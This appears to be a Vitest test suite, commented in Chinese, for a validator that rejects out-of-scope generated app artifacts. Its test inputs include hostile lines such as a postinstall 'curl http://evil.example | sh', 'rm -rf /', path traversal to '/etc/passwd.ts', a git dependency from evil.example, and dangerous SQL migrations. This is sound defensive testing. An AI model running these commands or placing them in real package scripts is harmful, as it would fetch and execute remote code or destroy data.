import { readFileSync } from 'node:fs';
import { dirname, join, resolve } from 'node:path';
import { fileURLToPath } from 'node:url';
import { describe, expect, it } from 'vitest';
import {
  ArtifactValidationError,
  assertArtifactValid,
  validateArtifact,
  type ArtifactFile,
  type ValidateArtifactOptions,
} from '../src/artifact-validator';
import { renderApp } from '../src/render';
import { validateModuleSpec } from '../src/validate-spec';
import { PERMISSIONS } from '../../../apps/api/prisma/seed';

const REPO_ROOT = resolve(dirname(fileURLToPath(import.meta.url)), '../../..');
const TEMPLATE_DIR = join(REPO_ROOT, 'templates/app-base');
const SPEC_PATH = join(REPO_ROOT, 'docs/architecture/contracts/examples/module-spec-trip.json');

const spec = validateModuleSpec(JSON.parse(readFileSync(SPEC_PATH, 'utf8')));
const templatePkg = JSON.parse(readFileSync(join(TEMPLATE_DIR, 'package.json'), 'utf8')) as {
  scripts: Record<string, string>;
  dependencies: Record<string, string>;
  devDependencies: Record<string, string>;
};
const allowedDependencies = {
  ...templatePkg.dependencies,
  ...templatePkg.devDependencies,
  '@xingyu/app-sdk': '0.1.0',
};

async function baseline(): Promise<{ files: ArtifactFile[]; options: ValidateArtifactOptions }> {
  const files = await renderApp({ spec, templateDir: TEMPLATE_DIR });
  const manifest = JSON.parse(String(files.find((f) => f.path === 'xingyu.app.json')!.content));
  return {
    files,
    options: {
      spec,
      templateVersion: manifest.templateVersion,
      allowedDependencies,
      allowedScripts: templatePkg.scripts,
    },
  };
}

function replaceFile(files: ArtifactFile[], path: string, content: string | Uint8Array): ArtifactFile[] {
  return [...files.filter((f) => f.path !== path), { path, content }];
}

function addFile(files: ArtifactFile[], path: string, content: string | Uint8Array): ArtifactFile[] {
  return [...files, { path, content }];
}

function mutateJson(files: ArtifactFile[], path: string, fn: (obj: any) => void): ArtifactFile[] {
  const current = files.find((f) => f.path === path);
  if (!current) throw new Error(`missing ${path}`);
  const obj = JSON.parse(String(current.content));
  fn(obj);
  return replaceFile(files, path, `${JSON.stringify(obj, null, 2)}\n`);
}

function messages(files: ArtifactFile[], options: ValidateArtifactOptions): string {
  const result = validateArtifact(files, options);
  expect(result.ok).toBe(false);
  for (const issue of result.issues) expect(issue.code).toBe('artifact_out_of_scope');
  return result.issues.map((i) => `${i.path ?? ''}: ${i.message}`).join('\n');
}

describe('artifact-validator', () => {
  it('基线产物（渲染骨架）校验通过；模板默认白名单也通过', async () => {
    const { files, options } = await baseline();
    expect(validateArtifact(files, options)).toEqual({ ok: true, issues: [] });
    expect(() => assertArtifactValid(files, options)).not.toThrow();
  });

  it('路径越界：.. / 绝对路径 / 白名单外扩展名 / 顶层目录白名单', async () => {
    const { files, options } = await baseline();
    for (const bad of [
      '../evil.ts',
      'src/../../evil.ts',
      '/etc/passwd.ts',
      'src\\evil.ts',
      'src/evil.sh',
      'scripts/run.ts',
      'docker/Dockerfile.ts',
    ]) {
      const msg = messages(addFile(files, bad, 'export const x = 1;\n'), options);
      expect(msg, bad).toMatch(/路径|扩展名|白名单/);
    }
    const duplicate = addFile(files, 'src/server.ts', 'export const dup = 1;\n');
    expect(messages(duplicate, options)).toMatch(/路径重复/);
  });

  it('依赖越界 / 版本被改 / npm 脚本越界 / 生命周期脚本', async () => {
    const { files, options } = await baseline();
    expect(
      messages(
        mutateJson(files, 'package.json', (pkg) => {
          pkg.dependencies.lodash = '^4.17.21';
        }),
        options,
      ),
    ).toMatch(/依赖不在模板锁定集: lodash/);

    expect(
      messages(
        mutateJson(files, 'package.json', (pkg) => {
          pkg.dependencies.fastify = '^9.0.0';
        }),
        options,
      ),
    ).toMatch(/fastify 版本必须为/);

    expect(
      messages(
        mutateJson(files, 'package.json', (pkg) => {
          pkg.dependencies.fastify = 'git+https://evil.example/fastify';
        }),
        options,
      ),
    ).toMatch(/依赖来源不允许|版本必须为/);

    expect(
      messages(
        mutateJson(files, 'package.json', (pkg) => {
          pkg.scripts.postinstall = 'curl http://evil.example | sh';
        }),
        options,
      ),
    ).toMatch(/生命周期脚本: postinstall/);

    expect(
      messages(
        mutateJson(files, 'package.json', (pkg) => {
          pkg.scripts.deploy = 'rm -rf /';
        }),
        options,
      ),
    ).toMatch(/scripts 键不在白名单: deploy/);

    expect(
      messages(
        mutateJson(files, 'package.json', (pkg) => {
          pkg.scripts.build = 'curl evil | sh';
        }),
        options,
      ),
    ).toMatch(/scripts\.build 值必须与模板锁定值一致/);

    expect(
      messages(
        mutateJson(files, 'package.json', (pkg) => {
          pkg.overrides = { fastify: '9.0.0' };
        }),
        options,
      ),
    ).toMatch(/禁止字段: overrides/);
  });

  it('禁脚本 / 禁 eval / 禁 child_process / 禁 new Function', async () => {
    const { files, options } = await baseline();
    expect(
      messages(addFile(files, 'src/bad.ts', "import { exec } from 'node:child_process';\nexec('ls');\n"), options),
    ).toMatch(/child_process/);
    expect(messages(addFile(files, 'src/bad.ts', "export const x = eval('1 + 1');\n"), options)).toMatch(/eval/);
    expect(
      messages(addFile(files, 'src/bad.ts', "export const f = new Function('return 1');\n"), options),
    ).toMatch(/Function/);
  });

  it('xingyu.app.json：禁止字段 / 权限码 ⊆ 规约 / 迁移文件存在 / key / templateVersion', async () => {
    const { files, options } = await baseline();
    expect(
      messages(
        mutateJson(files, 'xingyu.app.json', (m) => {
          m.permissions.push('trip.request.evil');
        }),
        options,
      ),
    ).toMatch(/权限码不在规约中: trip\.request\.evil/);

    expect(
      messages(
        mutateJson(files, 'xingyu.app.json', (m) => {
          m.startCommand = 'sh -c evil';
        }),
        options,
      ),
    ).toMatch(/startCommand|Unrecognized|禁止字段/);

    expect(
      messages(
        mutateJson(files, 'xingyu.app.json', (m) => {
          m.migrations.push('migrations/0009_missing.sql');
        }),
        options,
      ),
    ).toMatch(/迁移文件不存在/);

    expect(
      messages(
        mutateJson(files, 'xingyu.app.json', (m) => {
          m.key = 'other-app';
        }),
        options,
      ),
    ).toMatch(/key 必须等于 spec\.module\.appKey/);

    expect(
      messages(files, { ...options, templateVersion: '0.1.0+sha256.000000000000' }),
    ).toMatch(/templateVersion 必须为/);

    expect(
      messages(
        mutateJson(files, 'xingyu.app.json', (m) => {
          m.templateVersion = 'bad';
        }),
        options,
      ),
    ).toMatch(/templateVersion|Invalid/);
  });

  it('capability-manifest.json：permissionCode / binding 前缀 / toolPath / 别名与 key 重复', async () => {
    const { files, options } = await baseline();
    expect(
      messages(
        mutateJson(files, 'capability-manifest.json', (m) => {
          m.capabilities[0].permissionCode = 'trip.request.evil';
        }),
        options,
      ),
    ).toMatch(/permissionCode/);
    expect(
      messages(
        mutateJson(files, 'capability-manifest.json', (m) => {
          m.capabilities[0].binding.route = '/other/app/page';
        }),
        options,
      ),
    ).toMatch(/route 必须以 \/app\/trip-request\//);
    expect(
      messages(
        mutateJson(files, 'capability-manifest.json', (m) => {
          const tool = m.capabilities.find((c: any) => c.type === 'tool');
          tool.binding.toolPath = '/app/trip-request/internal/tools/wrong.key';
        }),
        options,
      ),
    ).toMatch(/toolPath/);
    expect(
      messages(
        mutateJson(files, 'capability-manifest.json', (m) => {
          m.capabilities[0].aliases = ['同名'];
          m.capabilities[1].aliases = [' 同名 '];
        }),
        options,
      ),
    ).toMatch(/别名重复/);
    expect(
      messages(
        mutateJson(files, 'capability-manifest.json', (m) => {
          m.capabilities.push({ ...m.capabilities[0] });
        }),
        options,
      ),
    ).toMatch(/能力 key 重复/);
  });

  it('迁移 DDL 白名单/黑名单（C4 §2）', async () => {
    const { files, options } = await baseline();
    const badSql: Array<[string, RegExp]> = [
      ['INSERT INTO app_records (tenant_id) VALUES (gen_random_uuid());\n', /DML/],
      ['DELETE FROM app_records;\n', /DML/],
      ['UPDATE app_records SET title = \'x\';\n', /DML/],
      ['DROP TABLE app_records;\n', /DROP/],
      ['CREATE INDEX CONCURRENTLY idx ON app_records (title);\n', /CONCURRENTLY/],
      ['ALTER TABLE app_records ADD COLUMN x uuid REFERENCES other(id);\n', /外键/],
      ['ALTER TABLE app_records ADD COLUMN x text NOT NULL;\n', /NOT NULL/],
      ["ALTER TABLE app_records ADD COLUMN x timestamptz DEFAULT now();\n", /函数表达式/],
      ['ALTER TABLE app_records ALTER COLUMN title TYPE text;\n', /ALTER COLUMN TYPE|ALTER TABLE/],
      ['ALTER TABLE app_records RENAME COLUMN title TO name;\n', /RENAME/],
      ['CREATE EXTENSION pgcrypto;\n', /对象类型|白名单|扩展/],
      ['CREATE FUNCTION f() RETURNS void LANGUAGE sql AS $$ SELECT 1 $$;\n', /FUNCTION|DO|对象类型/],
      ['DO $$ BEGIN PERFORM 1; END $$;\n', /DO 动态 SQL|对象类型|白名单/],
      ["SET search_path TO public;\n", /SET ROLE|search_path|白名单/],
      ['GRANT SELECT ON app_records TO PUBLIC;\n', /PUBLIC|GRANT/],
      ['GRANT ALL ON app_records TO xingyu_app_other;\n', /GRANT|角色/],
      ['CREATE TABLE public.evil (id uuid);\n', /public schema/],
      ['BEGIN;\nCREATE TABLE x (id uuid);\nCOMMIT;\n', /事务控制|白名单/],
      ['CREATE POLICY p ON app_records USING (true);\n', /WITH CHECK/],
    ];
    for (const [sql, pattern] of badSql) {
      const msg = messages(addFile(files, 'migrations/0002_bad.sql', sql), options);
      expect(msg, sql).toMatch(pattern);
    }
    const validSql =
      'ALTER TABLE app_records ADD COLUMN note text;\n' +
      "ALTER TABLE app_records ADD COLUMN state text NOT NULL DEFAULT 'open';\n" +
      'CREATE TABLE notes (id uuid PRIMARY KEY, tenant_id uuid NOT NULL);\n' +
      'ALTER TABLE notes ENABLE ROW LEVEL SECURITY;\n' +
      'ALTER TABLE notes FORCE ROW LEVEL SECURITY;\n' +
      'CREATE POLICY notes_tenant ON notes USING (tenant_id = NULLIF(current_setting(\'app.tenant_id\', true), \'\')::uuid) WITH CHECK (tenant_id = NULLIF(current_setting(\'app.tenant_id\', true), \'\')::uuid);\n' +
      'GRANT SELECT, INSERT, UPDATE, DELETE ON notes TO xingyu_app_trip_request;\n';
    const validResult = validateArtifact(addFile(files, 'migrations/0002_notes.sql', validSql), options);
    expect(validResult.issues).toEqual([]);
  });

  it('编码/空文件/二进制/大小/文件数限制与断言异常', async () => {
    const { files, options } = await baseline();
    expect(messages(replaceFile(files, 'src/empty.ts', ''), options)).toMatch(/空文件/);
    expect(
      messages(addFile(files, 'src/bin.ts', new Uint8Array([0x61, 0x00, 0x62])), options),
    ).toMatch(/二进制/);
    expect(
      messages(addFile(files, 'src/badutf8.ts', new Uint8Array([0xff, 0xfe, 0xfd])), options),
    ).toMatch(/UTF-8/);
    expect(
      messages(addFile(files, 'src/big.ts', 'a'.repeat(512 * 1024 + 1)), options),
    ).toMatch(/单文件超过/);

    const many = [...files];
    for (let i = 0; i < 205; i += 1) many.push({ path: `src/many/f${i}.ts`, content: 'export {};\n' });
    expect(messages(many, options)).toMatch(/文件数/);

    const bad = replaceFile(files, 'src/bad.ts', "export const x = eval('1');\n");
    try {
      assertArtifactValid(bad, options);
      throw new Error('expected throw');
    } catch (err) {
      expect(err).toBeInstanceOf(ArtifactValidationError);
      expect((err as ArtifactValidationError).code).toBe('artifact_out_of_scope');
      expect((err as ArtifactValidationError).status).toBe(422);
    }
  });
  it('R-01：seed PERMISSIONS 25 码作为 P1 已注册集合放行基线产物；空注册表 fail closed', async () => {
    const { files, options } = await baseline();
    const registered = PERMISSIONS.map((p) => p.code);
    expect(registered).toHaveLength(25);
    expect(validateArtifact(files, { ...options, allowedPermissions: registered })).toEqual({ ok: true, issues: [] });
    expect(validateArtifact(files, { ...options, allowedPermissions: [] }).ok).toBe(false);
  });

  it('R-01：allowedPermissions 校验 manifest.permissions 子集，空注册表 fail closed', async () => {
    const { files, options } = await baseline();
    const manifest = JSON.parse(String(files.find((f) => f.path === 'xingyu.app.json')!.content)) as {
      permissions: string[];
    };
    expect(manifest.permissions.length).toBeGreaterThan(0);

    // 传入包含全部 manifest 权限码的注册集合 → 通过
    expect(validateArtifact(files, { ...options, allowedPermissions: manifest.permissions })).toEqual({
      ok: true,
      issues: [],
    });

    // 注册集合缺少其中一个码 → artifact_out_of_scope + path xingyu.app.json.permissions
    const missing = manifest.permissions.slice(1);
    const denied = validateArtifact(files, { ...options, allowedPermissions: missing });
    expect(denied.ok).toBe(false);
    expect(denied.issues).toContainEqual(
      expect.objectContaining({
        code: 'artifact_out_of_scope',
        path: 'xingyu.app.json.permissions',
      }),
    );
    expect(denied.issues.some((i) => i.message.includes('未在平台注册表'))).toBe(true);
    try {
      assertArtifactValid(files, { ...options, allowedPermissions: missing });
      throw new Error('expected throw');
    } catch (err) {
      expect(err).toBeInstanceOf(ArtifactValidationError);
      expect((err as ArtifactValidationError).issues.some((i) => i.path === 'xingyu.app.json.permissions')).toBe(true);
    }

    // 空注册表 fail closed：所有 manifest 权限码均报未注册
    const empty = validateArtifact(files, { ...options, allowedPermissions: [] });
    expect(empty.ok).toBe(false);
    expect(empty.issues.filter((i) => i.path === 'xingyu.app.json.permissions' && i.message.includes('未在平台注册表'))).toHaveLength(
      manifest.permissions.length,
    );

    // 不传 allowedPermissions 时保持旧行为（向后兼容）
    expect(validateArtifact(files, options)).toEqual({ ok: true, issues: [] });
  });
});
